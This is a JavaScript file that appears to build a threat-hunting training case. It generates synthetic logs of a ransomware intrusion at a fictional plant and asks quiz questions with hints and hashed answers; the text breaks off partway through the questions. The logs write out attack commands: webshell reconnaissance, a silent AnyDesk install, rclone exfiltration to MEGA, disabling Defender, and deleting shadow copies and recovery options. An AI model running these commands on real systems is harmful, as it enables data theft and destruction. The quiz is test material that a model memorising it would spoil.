/*
 * Case: Lights Out — Ember Ridge Plastics Inc.
 * Hands-on-keyboard ransomware: web scanning → webshell upload → AnyDesk →
 * creds from web.config → RDP → rclone exfil → backup destruction → encryption.
 *
 * Sources: web (IIS), process, network, auth, file, dns
 */
(function (root) {
  'use strict';
  const HUNT = root.HUNT;
  const { rng, T, eventLog } = HUNT.util;

  const DATE = '2026-09-12';
  const ORG = 'Ember Ridge Plastics Inc.';

  function build() {
    const { rnd, pick, between } = rng(20260912);
    const log = eventLog();
    const add = log.add;

    // ---------- environment ----------
    const WEB = { host: 'SRV-WEB01', ip: '10.20.5.10' };
    const DC = { host: 'SRV-DC01', ip: '10.20.0.10' };
    const FILE = { host: 'SRV-FILE01', ip: '10.20.0.20' };
    const SQL = { host: 'SRV-SQL01', ip: '10.20.0.30' };
    const BKP = { host: 'SRV-BKP01', ip: '10.20.0.40' };
    const MON = '10.20.0.50';
    const VPN = '10.20.99.5';
    const SERVERS = [WEB, DC, FILE, SQL, BKP];
    const FLOOR = [
      { host: 'FLOOR-01', ip: '10.20.10.11', user: 'n.cagle' },
      { host: 'FLOOR-02', ip: '10.20.10.12', user: 'r.voss' },
      { host: 'FLOOR-03', ip: '10.20.10.13', user: 't.mabry' },
      { host: 'FLOOR-04', ip: '10.20.10.14', user: 'd.pham' },
      { host: 'SUP-01', ip: '10.20.10.30', user: 'q.burns' },
    ];
    const ATK = '203.0.113.77';
    const BOT = '192.0.2.201';
    const ANYDESK = { dl: '198.51.100.60', relay: '198.51.100.61' };
    const RCLONE_DL = '198.51.100.90';
    const MEGA = ['198.51.100.141', '198.51.100.142', '198.51.100.143', '198.51.100.144'];
    const EXT = 'kiln';
    const NOTE = 'KILN_README.txt';

    const web = (sec, src_ip, method, uri, status, bytes, user_agent) =>
      add(sec, 'web', { host: WEB.host, src_ip, method, uri, status, bytes, user_agent });
    const proc = (sec, h, user, process, parent, cmd) =>
      add(sec, 'process', { host: h.host, user, process, parent, cmd, pid: between(1100, 15800) });
    const net = (sec, h, dest_ip, dest_port, process, bytes_out, bytes_in) =>
      add(sec, 'network', {
        host: h.host, src_ip: h.ip, dest_ip, dest_port,
        proto: { 80: 'http', 443: 'https', 445: 'smb', 1433: 'mssql', 3389: 'rdp', 2500: 'veeam', 10050: 'zabbix' }[dest_port] || 'tcp',
        process, bytes_out, bytes_in,
      });
    const dns = (sec, h, query, answer) => add(sec, 'dns', { host: h.host, src_ip: h.ip, query, qtype: 'A', answer });
    const auth = (sec, host, user, event_id, logon_type, src_ip, result) =>
      add(sec, 'auth', { host, user, event_id, logon_type, src_ip, result });
    const file = (sec, h, user, process, action, path, prev_path) =>
      add(sec, 'file', { host: h.host, user, process, action, path, prev_path: prev_path || '-' });

    const END = T(7, 0);
    const CHROME_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/128.0 Safari/537.36';

    // ================= background =================

    // --- monitoring: Zabbix checks the portal every minute ---
    const PORTAL_DOWN = T(3, 40, 31);
    for (let s = 15; s < END; s += 60) {
      const down = s > PORTAL_DOWN;
      web(s, MON, 'GET', '/portal/health', down ? 500 : 200, down ? 1208 : 61, 'Zabbix');
    }

    // --- suppliers using the portal overnight (different time zones) ---
    const SUPPLIERS = ['192.0.2.14', '192.0.2.19', '192.0.2.23', '192.0.2.37', '192.0.2.41', '192.0.2.52', '192.0.2.66', '192.0.2.71', '192.0.2.88', '192.0.2.93'];
    const UAS = [CHROME_UA, 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 Safari/605.1.15',
      'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:130.0) Gecko/20100101 Firefox/130.0'];
    for (let i = 0; i < 46; i++) {
      const ip = pick(SUPPLIERS);
      const ua = pick(UAS);
      let s = between(T(0, 2), T(6, 50));
      if (s > PORTAL_DOWN) continue; // portal is dead after encryption
      web(s, ip, 'GET', '/portal/login.aspx', 200, between(4100, 4400), ua);
      web(s += 1, ip, 'GET', '/portal/css/site.css', 200, 18311, ua);
      web(s += 0, ip, 'GET', '/portal/js/app.js', 200, 40522, ua);
      web(s += between(8, 30), ip, 'POST', '/portal/login.aspx', 302, 188, ua);
      const pages = between(1, 5);
      for (let p = 0; p < pages; p++) {
        s += between(10, 90);
        if (rnd() < 0.6) web(s, ip, 'GET', `/portal/orders.aspx?po=PO-${between(24000, 25999)}`, 200, between(9000, 22000), ua);
        else web(s, ip, 'GET', '/portal/invoices.aspx', 200, between(12000, 30000), ua);
      }
      web(s + between(5, 60), ip, 'GET', '/portal/logout.aspx', 302, 140, ua);
    }
    // a real supplier uploads their W-9 (the form works as intended)
    web(T(0, 51, 40), '192.0.2.41', 'GET', '/portal/vendor/w9upload.aspx', 200, 5120, UAS[1]);
    web(T(0, 52, 13), '192.0.2.41', 'POST', '/portal/vendor/w9upload.aspx', 200, 2210, UAS[1]);
    file(T(0, 52, 13), WEB, 'IIS APPPOOL\\Portal', 'w3wp.exe', 'create', 'C:\\inetpub\\portal\\uploads\\W9_AcmeResins.pdf');

    // --- random internet bot looking for WordPress (red herring) ---
    const BOTPATHS = ['/wp-login.php', '/xmlrpc.php', '/.env', '/.git/config', '/wp-admin/setup-config.php', '/phpmyadmin/', '/admin.php',
      '/wp-content/plugins/', '/config.json', '/.aws/credentials', '/server-status', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
      '/cgi-bin/luci', '/boaform/admin/formLogin', '/actuator/health', '/owa/auth/logon.aspx', '/remote/login', '/.DS_Store'];
    let bs = T(0, 33, 2);
    BOTPATHS.concat(BOTPATHS.slice(0, 9)).forEach((p) => {
      web(bs, BOT, rnd() < 0.85 ? 'GET' : 'POST', p, 404, 1245, 'Mozilla/5.0 zgrab/0.x');
      bs += between(1, 4);
    });
    web(bs + 2, BOT, 'GET', '/', 302, 152, 'Mozilla/5.0 zgrab/0.x');

    // --- authentication background ---
    // the portal talks to the MES database as svc_sql (network logons only)
    for (let s = T(0, 4, 20); s < END; s += 900 + between(-20, 20)) {
      auth(s, SQL.host, 'svc_sql', 4624, 3, WEB.ip, 'success');
      net(s, WEB, SQL.ip, 1433, 'w3wp.exe', between(1500, 9000), between(3000, 60000));
    }
    // night shift clients pulling MES data and saving to the file server
    FLOOR.forEach((f) => {
      for (let s = between(0, 900); s < END; s += between(240, 900)) {
        net(s, f, SQL.ip, 1433, f.host === 'SUP-01' ? 'EXCEL.EXE' : 'MESClient.exe', between(800, 6000), between(2000, 90000));
        if (rnd() < 0.25) net(s + 3, f, FILE.ip, 445, 'System', between(2000, 60000), between(2000, 300000));
        if (rnd() < 0.12) auth(s, FILE.host, f.user, 4624, 3, f.ip, 'success');
        if (rnd() < 0.2) {
          const d = pick([['time.windows.com', '52.148.114.188'], ['mes-updates.moldtrak.com', '192.0.2.120'], ['www.msftconnecttest.com', '13.107.4.52'], ['settings-win.data.microsoft.com', '20.42.65.85']]);
          dns(s + 1, f, d[0], d[1]);
        }
      }
      proc(between(T(0, 5), T(0, 40)), f, f.user, f.host === 'SUP-01' ? 'EXCEL.EXE' : 'MESClient.exe', 'explorer.exe',
        f.host === 'SUP-01' ? '"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE" "\\\\SRV-FILE01\\Production\\Shift Reports\\2026-09-12 Night.xlsx"'
          : '"C:\\Program Files\\MoldTrak\\MESClient.exe" /line ' + f.host.slice(-2));
    });
    // shift supervisor updates the shift report every hour
    for (let h = 0; h < 6; h++) {
      file(T(h, 50) + between(0, 500), FILE, 'q.burns', 'System', 'modify', 'D:\\Shares\\Production\\Shift Reports\\2026-09-12 Night.xlsx');
    }
    // scheduled stuff on servers
    SERVERS.forEach((h) => {
      for (let hr = 0; hr < 7; hr++) {
        proc(T(hr, 7) + between(0, 300), h, 'SYSTEM', 'MpCmdRun.exe', 'svchost.exe',
          '"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24080.9-0\\MpCmdRun.exe" -SignatureUpdate -ScheduleJob');
        dns(T(hr, 7) + between(301, 320), h, 'go.microsoft.com', '23.53.120.39');
        net(T(hr, 7) + between(321, 330), h, '23.53.120.39', 443, 'MpCmdRun.exe', between(1200, 3000), between(4000, 900000));
      }
      net(between(T(0, 0), T(0, 59)), h, MON, 10050, 'zabbix_agentd.exe', 400, 200);
    });
    for (let s = 30; s < END; s += 300) SERVERS.forEach((h) => net(s + between(0, 20), h, MON, 10050, 'zabbix_agentd.exe', between(300, 900), between(100, 300)));
    proc(T(0, 0, 3), WEB, 'SYSTEM', 'w3wp.exe', 'svchost.exe', 'c:\\windows\\system32\\inetsrv\\w3wp.exe -ap "Portal" -v "v4.0" -h "C:\\inetpub\\temp\\apppools\\Portal\\Portal.config"');

    // --- MSP tech checks the backup console over VPN (red herring) ---
    auth(T(0, 20, 30), BKP.host, 'msp.tech', 4624, 10, VPN, 'success');
    auth(T(0, 20, 30), BKP.host, 'msp.tech', 4672, 10, VPN, 'success');
    proc(T(0, 21, 2), BKP, 'msp.tech', 'Veeam.Backup.Shell.exe', 'explorer.exe', '"C:\\Program Files\\Veeam\\Backup and Replication\\Console\\veeam.backup.shell.exe"');
    proc(T(0, 34, 50), BKP, 'msp.tech', 'cmd.exe', 'explorer.exe', 'cmd.exe /c vssadmin list shadows');

    // --- nightly Veeam backup: big but internal (red herring for exfil) ---
    [FILE, SQL].forEach((h) => {
      auth(T(1, 0, 4), h.host, 'svc_veeam', 4624, 3, BKP.ip, 'success');
      proc(T(1, 0, 8), h, 'SYSTEM', 'VeeamAgent.exe', 'Veeam.EndPoint.Service.exe', '"C:\\Program Files (x86)\\Veeam\\Backup Transport\\x64\\VeeamAgent.exe" -job "ERP-Servers" -incremental');
      for (let s = T(1, 0, 30); s < T(1, 44); s += between(60, 140)) net(s, h, BKP.ip, 2500, 'VeeamAgent.exe', between(40e6, 120e6), between(20000, 90000));
      file(T(1, 44, 10), BKP, 'svc_veeam', 'VeeamAgent.exe', 'create', `E:\\Backups\\ERP-Servers\\${h.host}D2026-09-12T010012_${h.host === FILE.host ? '5A1C' : '77E0'}.vib`);
    });

    // ================= the intrusion =================

    // 1) directory brute force with ffuf
    const WORDS = ['admin', 'administrator', 'api', 'app', 'assets', 'auth', 'backup', 'backups', 'bin', 'cgi-bin', 'config', 'console', 'content',
      'css', 'dashboard', 'data', 'db', 'debug', 'default', 'dev', 'docs', 'download', 'downloads', 'error', 'export', 'files', 'health', 'help',
      'images', 'img', 'import', 'include', 'includes', 'index', 'install', 'internal', 'invoices', 'js', 'legacy', 'lib', 'log', 'login', 'logs',
      'manage', 'manager', 'old', 'orders', 'panel', 'portal', 'private', 'reports', 'scripts', 'secure', 'server', 'service', 'services',
      'setup', 'shop', 'staging', 'static', 'status', 'supplier', 'suppliers', 'support', 'system', 'temp', 'test', 'tmp', 'tools', 'upload',
      'uploads', 'user', 'users', 'vendor', 'vendors', 'web', 'webadmin', 'wwwroot', 'xml'];
    const FOUND = {
      'login.aspx': [200, 4211], 'health': [200, 61], 'css/': [403, 1233], 'js/': [403, 1233], 'vendor/': [403, 1233],
      'uploads/': [403, 1233], 'api/': [401, 1293], 'orders.aspx': [302, 152], 'invoices.aspx': [302, 152], 'index.aspx': [302, 152],
    };
    const FFUF = 'Fuzz Faster U Fool v2.1.0-dev';
    let fs = T(1, 12, 4);
    WORDS.forEach((w) => ['', '/', '.aspx', '.bak', '.config', '.zip'].forEach((ext) => {
      const p = w + ext;
      const [st, b] = FOUND[p] || [404, 1245];
      web(fs, ATK, 'GET', '/portal/' + p, st, b, FFUF);
      if (rnd() < 0.55) fs += 1;
    }));
    fs = T(1, 19, 2);
    WORDS.forEach((w) => ['', '.aspx'].forEach((ext) => {
      const p = w + ext;
      const hit = p === 'w9upload.aspx';
      web(fs, ATK, 'GET', '/portal/vendor/' + p, hit ? 200 : 404, hit ? 5120 : 1245, FFUF);
      if (rnd() < 0.5) fs += 1;
    }));
    web(T(1, 19, 51), ATK, 'GET', '/portal/vendor/w9upload.aspx', 200, 5120, FFUF);

    // 2) webshell upload through the W-9 form
    const SHELL = 'C:\\inetpub\\portal\\uploads\\w9_form.aspx';
    web(T(1, 23, 40), ATK, 'GET', '/portal/vendor/w9upload.aspx', 200, 5120, CHROME_UA);
    web(T(1, 24, 55), ATK, 'POST', '/portal/vendor/w9upload.aspx', 200, 2210, CHROME_UA);
    file(T(1, 24, 55), WEB, 'SYSTEM', 'w3wp.exe', 'create', SHELL);
    web(T(1, 25, 30), ATK, 'GET', '/portal/uploads/w9_form.aspx', 200, 734, 'python-requests/2.32.3');

    // 3) commands through the webshell (app pool runs as SYSTEM: misconfigured)
    const shellCmd = (sec, cmd, bytes) => {
      web(sec - 1, ATK, 'POST', '/portal/uploads/w9_form.aspx', 200, bytes || between(300, 4000), 'python-requests/2.32.3');
      proc(sec, WEB, 'SYSTEM', 'cmd.exe', 'w3wp.exe', 'cmd.exe /c ' + cmd);
    };
    shellCmd(T(1, 25, 41), 'whoami', 312);
    shellCmd(T(1, 26, 10), 'hostname', 298);
    shellCmd(T(1, 26, 52), 'ipconfig /all', 2902);
    shellCmd(T(1, 27, 30), 'net user /domain', 1840);
    shellCmd(T(1, 28, 5), 'dir C:\\inetpub\\portal', 2210);
    shellCmd(T(1, 28, 44), 'type C:\\inetpub\\portal\\web.config', 3815);
    shellCmd(T(1, 31, 20), 'nltest /dclist:emberridge.local', 640);
    shellCmd(T(1, 32, 58), 'powershell -nop -c "Invoke-WebRequest https://download.anydesk.com/AnyDesk.exe -OutFile C:\\ProgramData\\AnyDesk.exe"', 290);
    proc(T(1, 33, 0), WEB, 'SYSTEM', 'powershell.exe', 'cmd.exe', 'powershell -nop -c "Invoke-WebRequest https://download.anydesk.com/AnyDesk.exe -OutFile C:\\ProgramData\\AnyDesk.exe"');
    dns(T(1, 33, 1), WEB, 'download.anydesk.com', ANYDESK.dl);
    net(T(1, 33, 2), WEB, ANYDESK.dl, 443, 'powershell.exe', 2210, 5243392);
    file(T(1, 33, 6), WEB, 'SYSTEM', 'powershell.exe', 'create', 'C:\\ProgramData\\AnyDesk.exe');

    // 4) AnyDesk for a full remote desktop
    shellCmd(T(1, 34, 15), 'C:\\ProgramData\\AnyDesk.exe --install C:\\ProgramData\\AnyDesk --start-with-win --silent', 120);
    proc(T(1, 34, 16), WEB, 'SYSTEM', 'AnyDesk.exe', 'cmd.exe', 'C:\\ProgramData\\AnyDesk.exe --install C:\\ProgramData\\AnyDesk --start-with-win --silent');
    shellCmd(T(1, 34, 40), 'echo Emb3r!R1dge#2026 | C:\\ProgramData\\AnyDesk\\AnyDesk.exe --set-password', 98);
    shellCmd(T(1, 35, 2), 'C:\\ProgramData\\AnyDesk\\AnyDesk.exe --get-id', 104);
    dns(T(1, 35, 9), WEB, 'relay-8a3c41f2.net.anydesk.com', ANYDESK.relay);
    for (let s = T(1, 35, 10); s < T(3, 58); s += between(40, 220)) {
      const active = s > T(1, 50) && s < T(3, 50);
      net(s, WEB, ANYDESK.relay, 443, 'AnyDesk.exe', active ? between(40000, 900000) : between(300, 1200), active ? between(400000, 9000000) : between(300, 1200));
    }

    // 5) interactive logon on the web server with the database account from web.config
    auth(T(1, 52, 10), WEB.host, 'svc_sql', 4624, 2, '-', 'success');
    auth(T(1, 52, 10), WEB.host, 'svc_sql', 4672, 2, '-', 'success');
    proc(T(1, 52, 14), WEB, 'svc_sql', 'explorer.exe', 'userinit.exe', 'C:\\Windows\\explorer.exe');

    // 6) RDP to the file server, then the SQL server
    const rdp = (sec, target) => {
      proc(sec, WEB, 'svc_sql', 'mstsc.exe', 'explorer.exe', 'mstsc.exe /v:' + target.host);
      net(sec + 2, WEB, target.ip, 3389, 'mstsc.exe', between(200000, 900000), between(2e6, 9e6));
      auth(sec + 6, target.host, 'svc_sql', 4624, 10, WEB.ip, 'success');
      auth(sec + 6, target.host, 'svc_sql', 4672, 10, WEB.ip, 'success');
      proc(sec + 9, target, 'svc_sql', 'rdpclip.exe', 'svchost.exe', 'rdpclip');
      proc(sec + 10, target, 'svc_sql', 'explorer.exe', 'userinit.exe', 'C:\\Windows\\explorer.exe');
    };
    rdp(T(2, 4, 30), FILE);

    // 7) discovery + exfiltration with a renamed rclone on the file server
    proc(T(2, 9, 12), FILE, 'svc_sql', 'cmd.exe', 'explorer.exe', 'cmd.exe /c net share');
    proc(T(2, 10, 40), FILE, 'svc_sql', 'powershell.exe', 'explorer.exe',
      'powershell -c "Get-ChildItem D:\\Shares -Directory | % { $_.Name + \' \' + [math]::Round(((gci $_.FullName -Recurse | measure Length -Sum).Sum/1GB),1) }"');
    proc(T(2, 14, 3), FILE, 'svc_sql', 'powershell.exe', 'explorer.exe',
      'powershell -c "iwr https://downloads.rclone.org/v1.68.1/rclone-v1.68.1-windows-amd64.zip -OutFile C:\\PerfLogs\\r.zip"');
    dns(T(2, 14, 4), FILE, 'downloads.rclone.org', RCLONE_DL);
    net(T(2, 14, 5), FILE, RCLONE_DL, 443, 'powershell.exe', 1840, 22870211);
    file(T(2, 14, 11), FILE, 'svc_sql', 'powershell.exe', 'create', 'C:\\PerfLogs\\r.zip');
    proc(T(2, 15, 10), FILE, 'svc_sql', 'powershell.exe', 'explorer.exe', 'powershell -c "Expand-Archive C:\\PerfLogs\\r.zip C:\\PerfLogs\\"');
    file(T(2, 15, 12), FILE, 'svc_sql', 'powershell.exe', 'create', 'C:\\PerfLogs\\rclone-v1.68.1-windows-amd64\\rclone.exe');
    proc(T(2, 15, 44), FILE, 'svc_sql', 'cmd.exe', 'explorer.exe', 'cmd.exe /c move C:\\PerfLogs\\rclone-v1.68.1-windows-amd64\\rclone.exe C:\\PerfLogs\\veeamsync.exe');
    file(T(2, 15, 44), FILE, 'svc_sql', 'cmd.exe', 'rename', 'C:\\PerfLogs\\veeamsync.exe', 'C:\\PerfLogs\\rclone-v1.68.1-windows-amd64\\rclone.exe');
    file(T(2, 16, 30), FILE, 'svc_sql', 'notepad.exe', 'create', 'C:\\PerfLogs\\rc.conf');
    const exfil = (sec, share, remote, until) => {
      proc(sec, FILE, 'svc_sql', 'veeamsync.exe', 'cmd.exe',
        `C:\\PerfLogs\\veeamsync.exe copy D:\\Shares\\${share} ${remote} --config C:\\PerfLogs\\rc.conf --transfers 16 --max-age 3y --ignore-existing -q`);
      dns(sec + 1, FILE, 'g.api.mega.co.nz', '198.51.100.140');
      net(sec + 2, FILE, '198.51.100.140', 443, 'veeamsync.exe', 4100, 9800);
      MEGA.forEach((ip, i) => dns(sec + 3 + i, FILE, `gfs27${i}n1${20 + i}.userstorage.mega.co.nz`, ip));
      for (let s = sec + 6; s < until; s += between(25, 70)) net(s, FILE, pick(MEGA), 443, 'veeamsync.exe', between(30e6, 95e6), between(40000, 120000));
    };
    exfil(T(2, 18, 20), 'Engineering', 'mega:erp-eng', T(2, 39));
    rdp(T(2, 31, 0), SQL);
    exfil(T(2, 40, 5), 'Finance', 'mega:erp-fin', T(2, 57));

    // 8) kill the safety nets, then encrypt — SQL server first
    const ENC_NAME = 'C:\\PerfLogs\\winupd.exe';
    const evade = (sec, h) => {
      proc(sec, h, 'svc_sql', 'powershell.exe', 'explorer.exe', 'powershell -c "Set-MpPreference -DisableRealtimeMonitoring $true -DisableIOAVProtection $true -DisableBehaviorMonitoring $true"');
      proc(sec + 30, h, 'svc_sql', 'vssadmin.exe', 'cmd.exe', 'vssadmin.exe delete shadows /all /quiet');
      proc(sec + 48, h, 'svc_sql', 'wbadmin.exe', 'cmd.exe', 'wbadmin delete catalog -quiet');
      proc(sec + 70, h, 'svc_sql', 'bcdedit.exe', 'cmd.exe', 'bcdedit /set {default} recoveryenabled No');
      file(sec + 95, h, 'svc_sql', 'rdpclip.exe', 'create', ENC_NAME);
    };
    evade(T(3, 12, 10), SQL);
    evade(T(3, 18, 2), FILE);
    evade(T(3, 36, 30), WEB);
    proc(T(3, 25, 20), SQL, 'svc_sql', 'net.exe', 'cmd.exe', 'net stop MSSQLSERVER /y');

    const FILES = {
      [SQL.host]: {
        start: T(3, 26, 10), h: SQL,
        dirs: {
          'D:\\MSSQL\\Data': ['MES_Prod.mdf', 'MES_Prod_log.ldf', 'MoldTrak_Config.mdf', 'MoldTrak_Config_log.ldf', 'QualityDB.mdf', 'QualityDB_log.ldf'],
          'D:\\MSSQL\\Backup': ['MES_Prod_20260905.bak', 'MES_Prod_20260906.bak', 'MES_Prod_20260907.bak', 'MES_Prod_20260908.bak', 'MES_Prod_20260909.bak', 'MES_Prod_20260910.bak', 'MES_Prod_20260911.bak', 'QualityDB_20260911.bak'],
          'D:\\Exports': ['scrap_rates_2026.csv', 'oee_by_press_aug.csv', 'oee_by_press_sep.csv', 'cycle_times.csv', 'downtime_log_q3.csv'],
        },
      },
      [FILE.host]: {
        start: T(3, 31, 5), h: FILE,
        dirs: {
          'D:\\Shares\\Engineering': Array.from({ length: 34 }, (_, i) => (i % 3 ? `Mold-${4100 + i * 7} Rev${'ABCD'[i % 4]}.dwg` : `PartSpec-${2200 + i * 11}.pdf`)),
          'D:\\Shares\\Finance': ['AP Aging Aug.xlsx', 'AP Aging Sep.xlsx', 'AR Aging Sep.xlsx', 'Budget 2027 Draft.xlsx', 'Payroll Register 2026-08.xlsx', 'Payroll Register 2026-09.xlsx', 'Bank Rec Aug.xlsx', 'Vendor Master.xlsx', 'Resin Contracts 2026.pdf', 'Insurance Renewal.pdf', 'Capex Requests.xlsx', 'Tax Docs 2025.zip'],
          'D:\\Shares\\Production': ['Press Schedule Week 37.xlsx', 'Press Schedule Week 38.xlsx', 'Shift Reports\\2026-09-11 Day.xlsx', 'Shift Reports\\2026-09-11 Night.xlsx', 'Shift Reports\\2026-09-12 Night.xlsx', 'Setup Sheets.pdf', 'Changeover Checklist.docx', 'Scrap Log Sep.xlsx'],
          'D:\\Shares\\Quality': ['PPAP - Door Trim Bezel.pdf', 'PPAP - HVAC Vent Louver.pdf', 'Control Plan CP-118.xlsx', 'CMM Results Sep.xlsx', 'Customer Complaint 2026-031.docx', 'ISO 9001 Audit 2026.pdf', 'Gauge R&R Study.xlsx'],
          'D:\\Shares\\HR': ['Employee Roster.xlsx', 'Handbook 2026.pdf', 'Open Enrollment.pdf', 'I-9 Audit.xlsx', 'Write-ups 2026.docx', 'Benefits Census.xlsx'],
          'D:\\Shares\\Sales': ['Quote Q-26-0912.xlsx', 'Quote Q-26-0907.xlsx', 'Customer List.xlsx', 'Forecast FY27.xlsx', 'Price Increase Letter.docx', 'Tooling Amortization.xlsx'],
        },
      },
      [WEB.host]: {
        start: T(3, 40, 12), h: WEB,
        dirs: {
          'C:\\inetpub\\portal': ['web.config', 'login.aspx', 'orders.aspx', 'invoices.aspx', 'logout.aspx', 'health.aspx', 'Global.asax', 'index.aspx'],
          'C:\\inetpub\\portal\\bin': ['Portal.dll', 'Portal.Data.dll', 'Newtonsoft.Json.dll', 'Dapper.dll'],
          'C:\\inetpub\\portal\\vendor': ['w9upload.aspx'],
          'C:\\inetpub\\portal\\uploads': ['W9_AcmeResins.pdf', 'W9_GreenvilleColorants.pdf', 'W9_DelmarPackaging.pdf', 'w9_form.aspx'],
        },
      },
    };
    Object.values(FILES).forEach(({ start, h, dirs }) => {
      proc(start - 18, h, 'svc_sql', 'winupd.exe', 'explorer.exe', `${ENC_NAME} --paths ${h === WEB ? 'C:\\inetpub' : 'D:\\'} --threads 8 --note ${NOTE}`);
      let s = start;
      Object.entries(dirs).forEach(([dir, names]) => {
        file(s, h, 'svc_sql', 'winupd.exe', 'create', `${dir}\\${NOTE}`);
        names.forEach((n) => {
          s += between(0, 2);
          file(s, h, 'svc_sql', 'winupd.exe', 'rename', `${dir}\\${n}.${EXT}`, `${dir}\\${n}`);
        });
        s += between(1, 4);
      });
    });

    // portal and MES break; the floor notices
    for (let s = T(3, 27); s < T(3, 40); s += between(30, 90)) {
      const f = pick(FLOOR);
      net(s, f, SQL.ip, 1433, 'MESClient.exe', 600, 0);
    }
    proc(T(6, 38, 40), FLOOR[4], 'q.burns', 'notepad.exe', 'explorer.exe', 'notepad.exe "\\\\SRV-FILE01\\Production\\' + NOTE + '"');

    return log.finish();
  }

  HUNT.registerCase({
    id: 'ERP-2026-0912',
    slug: 'lights-out',
    title: 'Lights Out',
    org: ORG,
    DATE,
    difficulty: 'Advanced',
    est: '60–90 min',
    tagline: 'Ransomware hit overnight at a plastics plant. Find out how the attacker got in through the supplier portal.',
    learn: [
      'Analyse web server logs for scanning',
      'Find a webshell and what it ran',
      'Spot remote access tools (AnyDesk)',
      'Trace credentials found in config files',
      'Follow RDP between servers',
      'Catch renamed exfil tools and backup destruction',
      'Build an encryption timeline',
    ],
    sources: ['web', 'process', 'network', 'auth', 'file', 'dns'],
    briefing:
      'Saturday, Sept 12, 6:45 AM. The night-shift supervisor reports that MES is down on every press and none of the files on the shared drive will open. ' +
      'There\'s a ransom note in every folder. The plant is stopped. ' +
      'You have overnight logs (midnight to 7 AM) from the servers, including the IIS logs of the public supplier portal on SRV-WEB01. Find out how they got in, what they took, and how far they got.',
    placeholder: 'source=web | stats count by src_ip, status   |   press / to focus',
    examples: [
      ['source=web | stats count by src_ip, user_agent | sort -count', 'Who is hitting the public portal, and with what?'],
      ['source=web status=404 | stats count by src_ip', 'Lots of 404s from one IP usually means scanning.'],
      ['source=auth | stats count by user, logon_type, host', 'Which accounts log on where, and how (2 local · 3 network · 10 RDP)?'],
      ['source=network | stats sum(bytes_out) by host, dest_ip, process | sort -sum(bytes_out) | head 10', 'Biggest uploads. Internal or external?'],
      ['source=file | stats count by host, action', 'File activity by server. What spikes?'],
    ],
    fields: {
      web: 'host, src_ip, method, uri, status, bytes, user_agent',
      process: 'host, user, process, parent, cmd, pid',
      network: 'host, src_ip, dest_ip, dest_port, proto, process, bytes_out, bytes_in',
      auth: 'host, user, event_id (4624 ok · 4672 admin), logon_type (2 local · 3 network · 10 RDP), src_ip, result',
      file: 'host, user, process, action (create · modify · rename), path, prev_path',
      dns: 'host, src_ip, query, answer',
    },
    build,
    QUESTIONS: [
      {
        id: 'q1', title: 'Reconnaissance', norm: 'ip', hash: '315a93df',
        prompt: 'Two IPs probed the supplier portal overnight. One was a random bot that found nothing. The other found what it was looking for. What is the attacker\'s IP?',
        hint: 'source=web status=404 | stats count by src_ip, user_agent . Then check which scanner later got 200 responses on pages the bot never touched.',
        mitre: 'T1595.003 · Active Scanning: Wordlist Scanning',
        explain: 'ffuf (a directory brute-forcer) sent about 650 requests in 8 minutes and found /portal/vendor/w9upload.aspx, a file upload form. The zgrab bot only looked for WordPress and router pages that don\'t exist here.',
      },
      {
        id: 'q2', title: 'Webshell', norm: 'file', hash: 'da309b2b',
        prompt: 'The attacker uploaded a webshell through the portal. What was its filename?',
        hint: 'source=web src_ip=<attacker> method=POST, or source=file process=w3wp.exe . Suppliers upload PDFs. What else landed in the uploads folder?',
        mitre: 'T1505.003 · Server Software Component: Web Shell',
        explain: 'The W-9 form didn\'t check file types, so an .aspx file saved into a web-reachable folder became code the server would run. Each POST to it ran a command.',
      },
      {
        id: 'q3', title: 'Running as', norm: 'user', hash: '100aff5c',
        prompt: 'Commands sent to the webshell ran under a very powerful account. Which one?',
        hint: 'source=process parent=w3wp.exe | table time host user cmd',
        mitre: 'T1190 · Exploit Public-Facing Application',
        explain: 'The Portal app pool was set to run as LocalSystem instead of its own low-privilege identity (IIS APPPOOL\\Portal). One upload bug gave the attacker full control of the server.',
      },
      {
        id: 'q4', title: 'Remote control', norm: 'proc', hash: '34378e21',
        prompt: 'The attacker installed a legitimate remote-access tool to get a full desktop on the web server. Which tool?',
        hint: 'Look at what PowerShell downloaded on SRV-WEB01, then: source=network host=SRV-WEB01 | stats count sum(bytes_in) by process, dest_ip',
        mitre: 'T1219 · Remote Access Software',
        explain: 'Ransomware crews love AnyDesk: it is signed, usually allowed through firewalls, and gives them a GUI. It was installed silently, set to start with Windows, and given a password.',
      },
      {
        id: 'q5', title: 'Borrowed credentials', norm: 'user', hash: '9070c6b0',
        prompt: 'The attacker read web.config and found a domain account\'s password. Which account did they then log in with?',
        hint: 'That account normally only makes network logons (type 3) from the web server to the database. source=auth logon_type!=3 | stats count by user, host, logon_type',
        mitre: 'T1552.001 · Unsecured Credentials: Credentials In Files',
        explain: 'svc_sql\'s password sat in a plaintext connection string. It is also a local admin on several servers, so one config file unlocked the network.',
      },
      {
        id: 'q6', title: 'First hop', norm: 'host', hash: '37703dd5',
        prompt: 'From the web server, which server did the attacker RDP into first? (hostname)',
        hint: 'source=auth logon_type=10 | table time host user src_ip . The MSP technician connecting over VPN is expected.',
        mitre: 'T1021.001 · Remote Services: Remote Desktop Protocol',
        explain: 'A public-facing web server shouldn\'t be able to RDP into internal servers at all. Segmenting the DMZ would have stopped this.',
      },
      {
        id: 'q7', title: 'Exfiltration tool', norm: 'proc', hash: '8e9fb2ae',
        prompt: 'Data was uploaded to cloud storage before encryption. The tool was renamed to blend in. What is the real tool?',
        hint: 'source=network | stats sum(bytes_out) by host, dest_ip, process | sort -sum(bytes_out) . Ignore the backup traffic to SRV-BKP01, then read the process\'s command line and what was downloaded.',
        mitre: 'T1567.002 · Exfiltration to Cloud Storage',
        explain: 'rclone was downloaded, renamed to veeamsync.exe so it looked like backup software, and used to copy Engineering and Finance to MEGA. Most ransomware is now "double extortion": encrypt and threaten to leak.',
      },
      {
        id: 'q8', title: 'No way back', norm: 'proc', hash: 'd8a22c89',
        prompt: 'Before encrypting, the attacker deleted the Volume Shadow Copies so Windows couldn\'t restore files. Which built-in tool did that?',
        hint: 'source=process cmd="*shadows*". Careful: the MSP tech only listed shadows.',
        mitre: 'T1490 · Inhibit System Recovery',
